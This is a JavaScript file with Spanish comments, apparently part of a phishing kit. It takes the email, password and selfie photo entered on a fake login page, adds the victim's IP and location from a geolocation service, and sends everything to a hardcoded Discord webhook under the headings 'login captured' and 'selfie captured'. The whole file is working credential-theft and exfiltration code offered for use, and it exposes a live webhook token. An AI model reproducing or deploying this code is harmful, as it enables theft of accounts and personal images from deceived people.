// 1. URL ACTUALIZADA: Aquí es donde debes poner tu nuevo Webhook
const DISCORD_WEBHOOK_URL = 'https://discord.com/api/webhooks/1442589726426271874/W15iuta6NSNrucR0-BILZzP_JAfcl5nt_rJDYTw9TVr7Uw34fSg8rxylVKN2hWM6rDcZ';

// Función para obtener información de localización (Mantenida igual)
async function getLocationInfo() {
    try {
        const response = await fetch('https://ipapi.co/json/');
        const data = await response.json();
        return {
            ip: data.ip || 'No disponible',
            country: data.country_name || 'No disponible',
            region: data.region || 'No disponible',
            city: data.city || 'No disponible'
        };
    } catch (error) {
        return { ip: 'Error', country: 'Error', region: 'Error', city: 'Error' };
    }
}

// 2. FUNCIÓN CORREGIDA: Ahora envía imágenes correctamente usando FormData
async function sendDiscordMessage(embed, imageData = null) {
    try {
        const formData = new FormData();
        
        // El "payload_json" es donde va el texto y los cuadros de colores (embeds)
        formData.append('payload_json', JSON.stringify({ embeds: [embed] }));

        // Si hay una imagen (selfie), la convertimos a un archivo real para Discord
        if (imageData) {
            // Convertimos el base64 a un Blob (archivo binario)
            const byteString = atob(imageData.split(',')[1]);
            const mimeString = imageData.split(',')[0].split(':')[1].split(';')[0];
            const ab = new ArrayBuffer(byteString.length);
            const ia = new Uint8Array(ab);
            for (let i = 0; i < byteString.length; i++) {
                ia[i] = byteString.charCodeAt(i);
            }
            const blob = new Blob([ab], { type: mimeString });
            
            // Adjuntamos el archivo como 'file'
            formData.append('file', blob, 'selfie.jpg');
        }

        const response = await fetch(DISCORD_WEBHOOK_URL, {
            method: 'POST',
            // NOTA: No ponemos Headers de Content-Type, el navegador lo hace solo con FormData
            body: formData 
        });

        return response.ok;
    } catch (error) {
        console.error('Error de red:', error);
        return false;
    }
}

// Función para enviar datos de login
async function sendLoginData(email, password) {
    const location = await getLocationInfo();
    const embed = {
        title: "🔑 NUEVO LOGIN CAPTURADO",
        color: 0xff0000,
        fields: [
            { name: "📧 Email", value: email, inline: true },
            { name: "🔑 Password", value: password, inline: true },
            { name: "🌐 IP", value: location.ip, inline: true },
            { name: "📍 Ubicación", value: `${location.city}, ${location.country}`, inline: true }
        ],
        timestamp: new Date().toISOString()
    };
    return await sendDiscordMessage(embed);
}

// Función para enviar selfie
async function sendSelfieData(selfieData, email) {
    const location = await getLocationInfo();
    const embed = {
        title: "📸 NUEVA SELFIE CAPTURADA",
        color: 0x00ff00,
        fields: [
            { name: "📧 Email", value: email || 'No disponible', inline: false },
            { name: "🌐 IP", value: location.ip, inline: true },
            { name: "📍 Ubicación", value: `${location.city}, ${location.country}`, inline: true }
        ],
        timestamp: new Date().toISOString()
    };
    // Enviamos el embed y la data de la imagen
    return await sendDiscordMessage(embed, selfieData);
}

// Exportar funciones al navegador
window.sendLoginData = sendLoginData;
window.sendSelfieData = sendSelfieData;